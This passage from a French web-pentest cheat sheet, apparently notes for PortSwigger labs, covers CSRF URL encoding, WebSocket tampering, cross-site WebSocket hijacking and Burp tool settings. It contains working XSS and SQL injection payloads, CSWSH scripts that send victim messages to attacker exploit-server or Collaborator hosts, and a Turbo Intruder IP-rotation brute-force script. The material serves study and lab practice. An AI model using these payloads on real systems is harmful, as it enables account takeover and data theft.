// CSRF-C3 pose cookie depuis XSS sous-domaine
document.cookie = "csrfKey=<K>; Domain=.example.com; Path=/; SameSite=None; Secure";
```

### CSRF - Encodage d'URL

| Séquence | Caractère | Quand l'utiliser |
|---|---|---|
| `%26` | `&` | dans la valeur d'un paramètre pour éviter qu'un décodage fende la valeur en deux params (gadget client-side redirect) |
| `%3b` | `;` | dans un `Set-Cookie` injecté par CRLF, pour attacher `SameSite=None` à la même directive |
| `%3F` | `?` | dans un chemin, pour qu'une query reste dans la valeur après normalisation |
| `%0d%0a` | CRLF | pour créer un nouvel en-tête dans une valeur reflétée |
| `%40` | `@` | dans la valeur d'un e-mail cible imbriqué dans une URL |

Encodage typique dans un query param imbriqué :
```
original : email=pwned@attacker.net&submit=1
dans un postId : email=pwned%40attacker.net%26submit=1
```

## WebSocket

Note détaillée : [[WebSockets]] ; fiches : [[WebSockets-altering-messages]], [[WebSockets-altering-handshake]], [[WebSockets-CSWSH]]

**Quand l'utiliser** : l'application utilise une WebSocket (`wss://`, handshake avec `Upgrade: websocket`, réponse `101 Switching Protocols`). Tester trois surfaces : le contenu des messages, le handshake, et la logique de session héritée du handshake (CSWSH).
**Détection** : dans Proxy > WebSockets history, repérer la direction et le format des messages. Dans HTTP history, confirmer que le handshake n'a que `Cookie: session=...` comme marqueur d'identité. Un `READY` du client suivi d'un rejeu serveur signale un CSWSH potentiel.

Placeholders propres à cette section : `<LAB>` pour `<lab-id>.web-security-academy.net`, `<EXPLOIT>` pour `<exploit-id>.exploit-server.net`, `<COLLAB>` pour un sous-domaine Burp Collaborator, `<SIBLING>` pour un sous-domaine partageant l'eTLD+1 avec `<LAB>`.

### WebSocket - Altération des messages

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| WS-M1 | Contenu de message rendu HTML côté destinataire | alert côté support ou autre user | voir aussi [[XSS]] pour des payloads alternatifs |
| WS-M2 | HTML-encoding fait par le client avant l'envoi | payload brut arrive côté serveur après intercept | taper `<` et vérifier qu'il part en `&lt;` pour détecter ce besoin |
| WS-M3 | Contenu stocké en base pour rejeu ultérieur | lignes supplémentaires visibles ou erreur SQL côté destinataire | voir [[#SQL injection]] pour les variantes par moteur |
| WS-M4 | Faille blind (SQLi, XXE) dans un champ du message | hit DNS ou HTTP dans Collaborator | dépend des privilèges et du moteur |

```json
// WS-M1 xss via contenu de message
{"message":"<img src=1 onerror='alert(1)'>"}
// WS-M2 même payload mais posé via Burp Intercept (client → serveur)
{"message":"<img src=1 onerror='alert(1)'>"}
// WS-M3 sqli union dans un message stocké
{"message":"' UNION SELECT username,password FROM users-- -"}
// WS-M4 blind sqli via collaborator, oracle mysql
{"message":"' AND LOAD_FILE(CONCAT('\\\\<MARQUEUR>.<COLLAB>\\a'))-- -"}
```

### WebSocket - Altération du handshake

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| WS-H1 | `X-Forwarded-For` consulté pour une IP allowlist ou blacklist | `101` au lieu de `401` quand le header est posé | ajouter le header dans Repeater avant Connect |
| WS-H2 | Validation d'`Origin` par regex lax ou acceptation de `null` | `101` depuis une origine attaquante | tester `null` (iframe sandboxed), préfixe, suffixe, absence |
| WS-H3 | Token signé dans la query du handshake qui a expiré | besoin de reconnecter avec un token frais | Burp WS Repeater > icône crayon > Reconnect |
| WS-H4 | `Sec-WebSocket-Protocol` consommé comme flag applicatif | connexion ouverte avec un rôle autre que prévu | rare mais à tester si l'app pousse un sous-protocole |

```http
// WS-H1 handshake avec X-Forwarded-For forgé
GET /chat HTTP/1.1
Host: <LAB>
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=<SESSION>
Upgrade: websocket
X-Forwarded-For: 1.1.1.1
```

```http
// WS-H2 origin null (depuis iframe sandboxed, voir note ci-dessous)
Origin: null
```

```html
<!-- WS-H2 iframe pour générer Origin=null depuis une page attaquante -->
<iframe sandbox="allow-scripts" srcdoc='<script>
  var ws = new WebSocket("wss://<LAB>/chat");
  ws.onmessage = e => fetch("https://<COLLAB>", {method:"POST",body:e.data});
</script>'></iframe>
```

```http
// WS-H4 sous-protocole forgé consommé comme flag
Sec-WebSocket-Protocol: admin
```

### WebSocket - Cross-site WebSocket hijacking

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| WS-C1 | Cookie session envoyé cross-site, aucun jeton dans le handshake | lignes `GET /exfil?msg=...` dans l'access log du `<EXPLOIT>` après Deliver to victim | lab PortSwigger "Cross-site WebSocket hijacking" |
| WS-C2 | Même situation, sans exploit server disponible | hits dans Burp Collaborator > Poll now | `no-cors` pour éviter un blocage CORS sur le POST |
| WS-C3 | L'application déclenche des actions sensibles via messages WS | effet observable côté compte victime | utile quand la lecture seule n'exfiltre rien d'intéressant |
| WS-C4 | Rejeu serveur en plusieurs messages + action conditionnelle | logs exfil + action réussie en séquence | state machine côté attaquant, voir le script |
| WS-C5 | Cookie en `SameSite=Strict`, XSS exploitable sur `<SIBLING>` | WS same-site depuis le sibling, cookie suit | combinaison avec [[CSRF-bypass-samesite]] CSRF-S3 |

```html
<!-- WS-C1 cswsh exfil minimal via exploit server -->
<script>
  var ws = new WebSocket('wss://<LAB>/chat');
  ws.onopen = () => ws.send('READY');
  ws.onmessage = e => fetch('https://<EXPLOIT>/exfil?msg=' + encodeURIComponent(e.data));
</script>
```

```html
<!-- WS-C2 cswsh exfil via collaborator -->
<script>
  var ws = new WebSocket('wss://<LAB>/chat');
  ws.onopen = () => ws.send('READY');
  ws.onmessage = e => fetch('https://<COLLAB>', {method:'POST', mode:'no-cors', body:e.data});
</script>
```

```html
<!-- WS-C3 cswsh envoi d'action au nom de la victime -->
<script>
  var ws = new WebSocket('wss://<LAB>/chat');
  ws.onopen = () => {
    ws.send(JSON.stringify({action:'update_email', email:'pwned@attacker-exploit.net'}));
  };
</script>
```

```html
<!-- WS-C4 cswsh lecture + action chainées -->
<script>
  var ws = new WebSocket('wss://<LAB>/chat');
  var step = 0;
  ws.onopen = () => ws.send('READY');
  ws.onmessage = e => {
    fetch('https://<EXPLOIT>/exfil?msg=' + encodeURIComponent(e.data));
    if (step === 0 && e.data.includes('CONNECTED')) {
      ws.send(JSON.stringify({action:'request_report'}));
      step = 1;
    }
  };
</script>
```

```javascript
// WS-C5 cswsh depuis un sibling avec xss (injection reflétée exploitée)
var ws = new WebSocket('wss://<LAB>/chat');
ws.onopen = () => ws.send('READY');
ws.onmessage = e => fetch('https://<EXPLOIT>/log?msg=' + encodeURIComponent(e.data));
```

## Outils Burp transverses

Les réglages d'outil sont rassemblés ici ; les thèmes ci-dessus y renvoient. Gabarit identique, sans colonne de moteur.

**Quand l'utiliser** : pour automatiser un test d'un thème (énumération, brute force, mesure de délai, relevé d'interactions).
**Détection** : sans objet, voir le thème concerné.

### Outils Burp - Intruder

| Réf. | Outil | Usage | Remarque |
|---|---|---|---|
| BRP-1 | Positions | Marquer la valeur à faire varier entre deux paragraphes | Le format de la marque est `§X§` |
| BRP-2 | Sniper | Une position, une liste | Mots de passe d'un compte, numéros d'identifiant |
| BRP-3 | Pitchfork | Deux listes alignées | Header de substitution d'adresse IP et candidat ; alternance d'un compte valide et d'un essai (avec une requête simultanée) |
| BRP-4 | Cluster bomb | Toutes les combinaisons | Account lockout avec Null payloads répétés ; index et caractère en Blind SQLi |
| BRP-5 | Payload processing | Transformer chaque candidat avant l'envoi | Hash MD5, Add prefix, Encode Base64 pour un cookie persistant |
| BRP-6 | Grep - Match | Repérer un texte dans chaque réponse | Message de réussite en Blind SQLi, texte d'une page connectée |
| BRP-7 | Grep - Extract | Extraire un fragment du message d'erreur | Différences subtiles entre deux messages |
| BRP-8 | Liste de payloads dédiée | Fuzzing - path traversal | Liste intégrée de Burp pour le path traversal |
| BRP-9 | Payload Numbers | Séquence de nombres | Octet de 1 à 255 pour un balayage, code à quatre chiffres |

### Outils Burp - Turbo Intruder

| Réf. | Outil | Usage | Remarque |
|---|---|---|---|
| BRP-10 | Script de changement d'adresse | Bypass de blocage par IP | Un seul marqueur de position sur le mot de passe ; l'adresse remplace une valeur de substitution dans la requête de base |

```python
# BRP-10 turbo intruder adresse ip aleatoire
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                            concurrentConnections=1,
                            requestsPerConnection=1,
                            pipeline=False
                            )

    for password in wordlists.clipboard:
        ip = "%d.%d.%d.%d" % (
            randint(1, 255), randint(1, 255), randint(1, 255), randint(1, 255)
        )
        req = target.req.replace("1.1.1.1", ip)
        engine.queue(req, password)


def handleResponse(req, interesting):
    table.add(req)
```

### Outils Burp - Collaborator

| Réf. | Outil | Usage | Remarque |
|---|---|---|---|
| BRP-11 | Collaborator | Obtenir un sous-domaine d'interaction pour `<COLLAB>` | Nécessite Burp Suite Professional |
| BRP-12 | Poll now | Relever les interactions DNS et HTTP reçues | Attendre un court délai après l'envoi ; un DNS seul peut venir d'un résolveur intermédiaire |
| BRP-13 | Exploit server | Domaine alternatif pour `<COLLAB>` et journal d'accès | Sert à lire les requêtes de la victime, par exemple un token ou un cookie |

### Outils Burp - Resource pool et sessions

| Réf. | Outil | Usage | Remarque |
|---|---|---|---|
| BRP-14 | Resource pool | Limiter à une requête simultanée | Délais mesurés, alternance de compte, macro de session |
| BRP-15 | Macro | Rejouer les étapes de connexion avant chaque essai | Par exemple une requête GET de la page de connexion, un POST de connexion, un GET de la page du code |
| BRP-16 | Règle de gestion de session | Lancer la macro avant chaque requête de l'attaque | Utile quand la session est coupée après quelques échecs |
| BRP-17 | Filtre Images de l'historique du proxy | Retrouver l'adresse de service des fichiers uploadés | Onglet HTTP history du proxy |
